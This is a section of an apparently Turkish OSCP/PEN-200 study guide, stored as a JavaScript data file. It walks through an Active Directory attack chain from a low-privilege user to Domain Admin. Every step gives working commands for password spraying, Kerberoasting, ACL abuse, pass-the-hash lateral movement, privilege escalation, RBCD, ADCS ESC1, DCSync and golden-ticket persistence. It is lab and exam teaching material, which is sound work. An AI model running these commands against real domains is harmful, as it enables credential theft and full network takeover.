/* Section 15 — Full Chain Walkthrough (external → Domain Admin)  (uses steps[]) */
window.GW.push({
  id: "fullchain",
  num: 15,
  navTitle: "Full Chain (Assembling)",
  title: "Full Chain Walkthrough — Assembling the Pieces (PEN-200 M24)",
  stage: "da",
  intro:
    "<p>Şimdiye kadar parçaları tek tek gördün: recon, enum, Kerberos, ACL, delegation, ADCS, dumping. " +
    "Bu bölüm hepsini <strong>tek bir gerçekçi zincire</strong> diziyor — dışarıdan (external) bir " +
    "foothold'dan başlayıp <strong>Domain Admin</strong>'e kadar. Senaryo: bir web servisinden ya da " +
    "assumed-breach ile <b>düşük yetkili bir domain kullanıcısı</b> (<code>$USER:$PASS</code>) elde ettin. " +
    "Buradan itibaren her adım bir önceki adımın çıktısını besliyor.</p>" +
    "<p>Zincir <b>doğrusal değil, döngüseldir</b>: her yeni cred/hash ele geçtiğinde " +
    "<b>enum'u sıfırdan tekrarla</b> ve BloodHound'da &quot;owned&quot; işaretini güncelle. Aşağıdaki 11 adım " +
    "OSCP AD setinin (2 client + 1 DC tarzı) tipik geçiş yoludur; her adımda &quot;takılırsan geri dön&quot; " +
    "notu var — sınavda takılmanın #1 sebebi eksik enum'dur.</p>",
  callouts: [
    { kind: "tip", text: "**Altın kural:** Her secret'tan sonra döngünün başına dön → [[method]]. Yeni cred = yeni share + yeni ACL + yeni spray hedefi. Zinciri ezberleme, **sinyal → aksiyon** refleksini kur." },
    { kind: "warn", text: "**OPSEC / lockout:** Password spray'de hesap-başına 1-2 deneme geçme; `--pass-pol` ile lockout eşiğini önceden öğren ([[enum]]). Kerberos araçları için **clock skew**'e dikkat: `sudo ntpdate $DC_IP` — yoksa `KRB_AP_ERR_SKEW` alırsın ([[kerberos]])." }
  ],
  tables: [
    {
      title: "Zincir haritası — hangi adım hangi bölüme dayanıyor",
      headers: ["#", "Adım", "Ele geçen", "Dayandığı bölüm"],
      rows: [
        ["1", "External recon & foothold", "İlk `$USER:$PASS`", "[[recon]]"],
        ["2", "Auth'lı domain enum + BloodHound", "user/grup/share/ACL grafiği", "[[enum]]"],
        ["3", "Password spray / AS-REP roast", "yeni user/hash", "[[preauth]]"],
        ["4", "Kerberoast (SPN)", "servis hesabı parolası", "[[kerberos]]"],
        ["5", "BloodHound shortest path", "DA'ya giden kenar (edge)", "[[method]]"],
        ["6", "ACL abuse", "hedef obje kontrolü", "[[acl]]"],
        ["7", "Lateral movement (2. host)", "ikinci makinede shell", "[[dumping]]"],
        ["8", "Local privesc", "makinede SYSTEM", "[[privesc]]"],
        ["9", "Delegation / ADCS (dallanma)", "impersonation / cert", "[[delegation]] · [[adcs]]"],
        ["10", "DCSync", "krbtgt + administrator hash", "[[dumping]]"],
        ["11", "DA doğrula + persistence", "Domain Admin + golden ticket", "[[kerberos]]"]
      ]
    }
  ],
  steps: [
    {
      title: "1) External recon & foothold — ilk kullanıcıyı al",
      desc: "Dışarıdan başla: tam port tara, açık servisleri (web, SMB, MSSQL) enum et ve ilk krediyi çıkar. " +
        "Web'de default/weak login, LFI, ya da anonim SMB share'de bir parola tipik foothold'dur. " +
        "**Assumed-breach** varyantında sana zaten bir `$USER:$PASS` verilir — onu doğrulayıp geç. " +
        "Detaylı port→bölüm haritası → [[recon]]. **Takılırsan:** hiç foothold yoksa UDP + vhost + tüm web dizinlerini yeniden tara; bir servisi atlamışsındır.",
      commands: [
        { label: "nmap", code: "# tüm portlar → sonra açık portlarda derin tarama\nsudo nmap -p- --min-rate 5000 -Pn -oA nmap/all $IP\nsudo nmap -p 53,80,88,135,139,389,443,445,464,636,1433,3268,5985 -sCV -oA nmap/deep $IP" },
        { label: "web", code: "# web foothold avı (default cred / dizin / vhost)\nwhatweb http://$IP\nferoxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/common.txt" },
        { label: "assumed-breach", code: "# sana cred verildiyse: geçerli mi? (foothold doğrulama)\nnxc smb $DC_IP -u '$USER' -p '$PASS'\n# çıktı sonunda [+] corp.local\\jdoe:Password123!  → geçerli" }
      ]
    },
    {
      title: "2) Auth'lı domain enum — kullanıcı, grup, share + BloodHound",
      desc: "İlk cred'i alınca **domain'in tamamını** haritala. `nxc` ile user/grup/share/pass-policy dök, " +
        "RID-brute ile tüm kullanıcı listesini çıkar (spray için altın), sonra **BloodHound**'u uzaktan topla. " +
        "Bu adım tüm zincirin haritasını verir → [[enum]]. **Takılırsan:** share'ler boşsa `--rid-brute` ile " +
        "user listesini yine de çıkar; LDAP anonim bağlanıyorsa `ldapsearch` ile naming context'i teyit et.",
      commands: [
        { label: "Linux", code: "# tam auth'lı enum — user listesini dosyaya dök\nnxc smb $DC_IP -u '$USER' -p '$PASS' --users --groups --shares --pass-pol\nnxc smb $DC_IP -u '$USER' -p '$PASS' --rid-brute 5000 | grep SidTypeUser\n# users.txt oluştur (sadece sAMAccountName)\nnxc smb $DC_IP -u '$USER' -p '$PASS' --users | awk '{print $5}' | sort -u > users.txt" },
        { label: "BloodHound", code: "# host'a dokunmadan uzaktan collect\nbloodhound-python -u '$USER' -p '$PASS' -d $DOMAIN -dc $DC_HOST -ns $DC_IP -c All --zip\n# çıkan .zip'i BloodHound GUI'ye sürükle-bırak" }
      ]
    },
    {
      title: "3) Password spray / AS-REP roast — yeni kullanıcı kazan",
      desc: "Elindeki listeye karşı **tek parolayı** yay (spray) ve AS-REP roastable (preauth kapalı) hesapları " +
        "avla. Spray'de **lockout eşiğine dikkat** — `--pass-pol` sonucuna göre hesap-başına 1 deneme. " +
        "AS-REP hash'i offline kırılır (**hashcat -m 18200**) → [[preauth]]. **Takılırsan:** spray boşsa mevsimlik " +
        "parola (`Winter2024!`, `$DOMAIN`+`123`) dene; AS-REP yoksa 4. adıma (Kerberoast) geç.",
      commands: [
        { label: "spray", code: "# tek parola → tüm kullanıcılar (lockout-güvenli, yavaş)\nkerbrute passwordspray -d $DOMAIN --dc $DC_IP users.txt '$PASS'\n# ele geçen NT hash'i de spray et (Pass-the-Hash)\nnxc smb $DC_IP -u users.txt -H $HASH --continue-on-success" },
        { label: "AS-REP", code: "# preauth kapalı hesapları roast et (cred gerekmez)\nGetNPUsers.py $DOMAIN/ -usersfile users.txt -no-pass -dc-ip $DC_IP -format hashcat -outputfile asrep.hash\n# offline kır\nhashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt" }
      ]
    },
    {
      title: "4) Kerberoast — SPN'li servis hesabını kır",
      desc: "Herhangi bir geçerli domain cred'i ile **SPN'e sahip hesapların** TGS biletini iste; bilet " +
        "hesabın NT hash'i ile şifreli olduğundan **hashcat -m 13100** ile offline kırılır. Servis hesapları " +
        "sık zayıf parolalıdır ve genelde ayrıcalıklıdır → [[kerberos]]. **Takılırsan:** hiç SPN yoksa ve bir obje " +
        "üzerinde `GenericAll` varsa **targeted Kerberoast** yap (6. adım / [[acl]]).",
      commands: [
        { label: "Linux", code: "# SPN'li hesapları listele + TGS iste\nGetUserSPNs.py $DOMAIN/'$USER':'$PASS' -dc-ip $DC_IP -request -outputfile kerb.hash\n# offline kır\nhashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt --force" },
        { label: "Rubeus", code: "# host içindeysen (Windows)\n.\\Rubeus.exe kerberoast /nowrap /outfile:kerb.hash" }
      ]
    },
    {
      title: "5) BloodHound shortest path — kırılan user'ı 'owned' işaretle",
      desc: "Yeni bir cred (3/4. adımdan) alınca BloodHound'da o principal'a sağ tık → **Mark as Owned**. " +
        "Sonra **Shortest Paths from Owned Principals** ve **Shortest Paths to Domain Admins** analizlerini çalıştır. " +
        "Grafik sana bir sonraki kenarı (ACL, delegation, session) söyler. **Takılırsan:** yol yoksa 2. adıma dön, " +
        "yeni cred ile enum'u tekrarla → [[method]]; genelde kaçırılan bir share/ACL vardır.",
      commands: [
        { label: "cypher", code: "# Owned işaretini komut satırından da koyabilirsin (neo4j)\nMATCH (u:User {name:'SVC_SQL@CORP.LOCAL'}) SET u.owned=true RETURN u" },
        { label: "cypher", code: "# owned'lardan DA'ya en kısa yol\nMATCH p=shortestPath((n {owned:true})-[*1..]->(g:Group))\nWHERE g.name STARTS WITH 'DOMAIN ADMINS'\nRETURN p" }
      ]
    },
    {
      title: "6) ACL abuse — grafikteki kenarı istismar et",
      desc: "BloodHound bir outbound object-control kenarı gösterdi: `ForceChangePassword`, `GenericAll`, " +
        "`GenericWrite`, `AddMember` ya da `WriteDacl`. Buna göre saldır → [[acl]]. `ForceChangePassword` → " +
        "hedefin parolasını sıfırla. `GenericAll`/`GenericWrite` (user) → **Shadow Credentials** ya da targeted " +
        "Kerberoast. `GenericAll` (grup) → kendini gruba ekle. **Takılırsan:** parola değişimi RC4/Kerberos " +
        "hatası verirse `-k` kullan veya clock skew'i düzelt; şüpheliysen `bloodyAD` en toleranslı araçtır.",
      commands: [
        { label: "ForceChangePassword", code: "# hedef kullanıcının parolasını zorla değiştir\nbloodyAD --host $DC_IP -d $DOMAIN -u '$USER' -p '$PASS' set password '$TARGET' 'Newpass123!'\n# impacket alternatifi\nchangepasswd.py $DOMAIN/'$TARGET'@$DC_IP -altuser '$USER' -altpass '$PASS' -reset -newpass 'Newpass123!'" },
        { label: "Shadow Creds", code: "# GenericWrite/GenericAll → msDS-KeyCredentialLink yaz, NT hash al\ncertipy shadow auto -u '$USER'@$DOMAIN -p '$PASS' -account '$TARGET' -dc-ip $DC_IP" },
        { label: "AddMember", code: "# grup üzerinde GenericAll → kendini ekle\nnet rpc group addmem 'TargetGroup' '$USER' -U \"$DOMAIN\"/\"$USER\"%\"$PASS\" -S $DC_IP" }
      ]
    },
    {
      title: "7) Lateral movement — ikinci host'a geç",
      desc: "Ele geçen cred/hash bir başka makinede local admin olabilir. Önce `nxc` ile **nerede admin'im?** " +
        "diye tara (`Pwn3d!` çıktısı), sonra o host'a shell al. Elinde parola yoksa **Pass-the-Hash** (`-H $HASH`) " +
        "kullan → [[dumping]]. Host'a düşünce `secretsdump`/mimikatz ile yeni secret dök. **Takılırsan:** WinRM (5985) " +
        "kapalıysa `wmiexec`/`psexec` (445) dene; `psexec` çalışmıyorsa SMB signing/AV olabilir, `wmiexec` daha sessiz.",
      commands: [
        { label: "nerede admin", code: "# hash/parola ile hangi host'ta local admin'im?\nnxc smb subnet.txt -u '$USER' -H $HASH | grep Pwn3d" },
        { label: "evil-winrm", code: "# WinRM (5985) açıksa — PtH ile shell\nevil-winrm -i $IP -u '$USER' -H $HASH" },
        { label: "impacket", code: "# WinRM kapalıysa — wmiexec (445) PtH\nwmiexec.py $DOMAIN/'$USER'@$IP -hashes $HASH\n# host içi secret dök\nsecretsdump.py $DOMAIN/'$USER'@$IP -hashes $HASH" }
      ]
    },
    {
      title: "8) Local privesc — makinede SYSTEM ol (gerekirse)",
      desc: "İkinci host'a düşük yetkiyle düştüysen SYSTEM'e yüksel. İlk refleks: `whoami /priv`. " +
        "**SeImpersonatePrivilege** varsa (servis/web hesaplarında sık) bir *potato* ile SYSTEM al → [[privesc]]. " +
        "Yoksa unquoted service path, weak service perms, AlwaysInstallElevated'ı tara (winPEAS). " +
        "**Takılırsan:** PrintSpoofer modern Server'da çalışmazsa **GodPotato**/**SigmaPotato** dene; " +
        "SeImpersonate yoksa winPEAS çıktısını baştan oku, bir servis/dosya yazma hakkı kaçmıştır.",
      commands: [
        { label: "Windows", code: "# önce yetkileri gör\nwhoami /priv\n# SeImpersonate varsa → SYSTEM\n.\\PrintSpoofer64.exe -i -c cmd\n.\\GodPotato.exe -cmd \"cmd /c whoami\"" },
        { label: "winPEAS", code: "# hızlı otomatik privesc taraması\n.\\winPEASx64.exe quiet fast" }
      ]
    },
    {
      title: "9) Delegation veya ADCS ile eskalasyon (dallanma)",
      desc: "Grafik seni doğrudan DA'ya vermiyorsa iki güçlü dal var. **(A) RBCD:** bir bilgisayar objesine " +
        "`GenericWrite`/`GenericAll` varsa, `msDS-AllowedToActOnBehalfOfOtherIdentity`'yi kendi (sahte) makinene " +
        "ayarlayıp S4U2Self+S4U2Proxy ile administrator adına o host'a bilet al → [[delegation]]. " +
        "**(B) ADCS ESC1:** enrollee-supplies-subject açık bir şablona `administrator` UPN'i ile sertifika iste," +
        "sonra o sertifikayla kimlik doğrulayıp NT hash al → [[adcs]]. **Takılırsan:** RBCD'de `addcomputer` " +
        "`MachineAccountQuota=0` ise başka bir owned makine hesabını kullan; ESC1'de Certipy `-target` FQDN ve clock skew'e dikkat.",
      commands: [
        { label: "RBCD", code: "# sahte makine hesabı ekle + RBCD yaz\naddcomputer.py $DOMAIN/'$USER':'$PASS' -computer-name 'FAKE$' -computer-pass 'Fake123!' -dc-ip $DC_IP\nrbcd.py -delegate-from 'FAKE$' -delegate-to '$TARGET$' -action write -dc-ip $DC_IP $DOMAIN/'$USER':'$PASS'\n# administrator adına bilet al → hedefe eriş\ngetST.py -spn cifs/$DC_HOST -impersonate administrator -dc-ip $DC_IP $DOMAIN/'FAKE$':'Fake123!'" },
        { label: "ADCS ESC1", code: "# zayıf şablon bul → administrator UPN ile cert iste\ncertipy find -u '$USER'@$DOMAIN -p '$PASS' -dc-ip $DC_IP -vulnerable -stdout\ncertipy req -u '$USER'@$DOMAIN -p '$PASS' -dc-ip $DC_IP -ca 'CORP-CA' -template 'VulnTemplate' -upn administrator@$DOMAIN\n# cert ile auth → NT hash\ncertipy auth -pfx administrator.pfx -dc-ip $DC_IP" }
      ]
    },
    {
      title: "10) DCSync — krbtgt ve administrator hash'ini çek",
      desc: "Artık **DCSync** hakkın (Replicating Directory Changes) olan bir principal'a ulaştın — bir DA, " +
        "ya da 6/9. adımda o hakkı verdiğin hesap. `secretsdump -just-dc` ile **krbtgt** ve **administrator** " +
        "NT hash'ini domain'i replikleyerek çek; DC'ye hiç dokunmadan → [[dumping]]. **Takılırsan:** " +
        "`DRSUAPI` reddi alırsan hesabın gerçekten DCSync hakkı yok — BloodHound'da `GetChangesAll` kenarını doğrula.",
      commands: [
        { label: "Linux", code: "# tüm NTDS'i replikle (krbtgt dahil)\nsecretsdump.py $DOMAIN/'$USER':'$PASS'@$DC_IP -just-dc\n# sadece krbtgt (golden ticket için)\nsecretsdump.py $DOMAIN/'$USER':'$PASS'@$DC_IP -just-dc-user krbtgt" },
        { label: "nxc", code: "# DA/DCSync hakkı varsa NTDS'i tek komutta dök\nnxc smb $DC_IP -u '$USER' -p '$PASS' --ntds" }
      ]
    },
    {
      title: "11) Domain Admin doğrula + persistence (golden ticket)",
      desc: "Zinciri kapat: **administrator NT hash'i** ile DC'ye Pass-the-Hash yapıp `whoami /groups`'ta " +
        "**Domain Admins**'i doğrula — sınav proof'u budur. Persistence için **krbtgt** hash'iyle bir " +
        "**Golden Ticket** hazırla; herhangi bir kullanıcı adına, istediğin yetkiyle TGT üretir → [[kerberos]]. " +
        "**Not (etik/lab):** Golden ticket kalıcı bir arka kapıdır; sınav/lab dışında dokunma, rapordan sonra krbtgt 2x rotate edilir.",
      commands: [
        { label: "doğrula", code: "# administrator hash ile DC'ye gir (proof)\nevil-winrm -i $DC_IP -u administrator -H $HASH\n# ya da tam shell\npsexec.py administrator@$DC_IP -hashes $HASH\n# içeride: whoami /groups  →  CORP\\Domain Admins  (Enabled)" },
        { label: "Golden Ticket", code: "# domain SID'i öğren (whoami /user ya da lookupsid)\nlookupsid.py $DOMAIN/'$USER':'$PASS'@$DC_IP 0 | grep 'Domain SID'\n# krbtgt hash + SID ile golden ticket üret\nticketer.py -nthash <krbtgt_nt_hash> -domain-sid $DOMAIN_SID -domain $DOMAIN administrator\nexport KRB5CCNAME=administrator.ccache\npsexec.py -k -no-pass $DOMAIN/administrator@$DC_HOST" },
        { label: "Rubeus", code: "# Windows tarafı golden ticket\n.\\Rubeus.exe golden /rc4:<krbtgt_nt_hash> /domain:$DOMAIN /sid:$DOMAIN_SID /user:administrator /ptt" }
      ]
    }
  ]
});
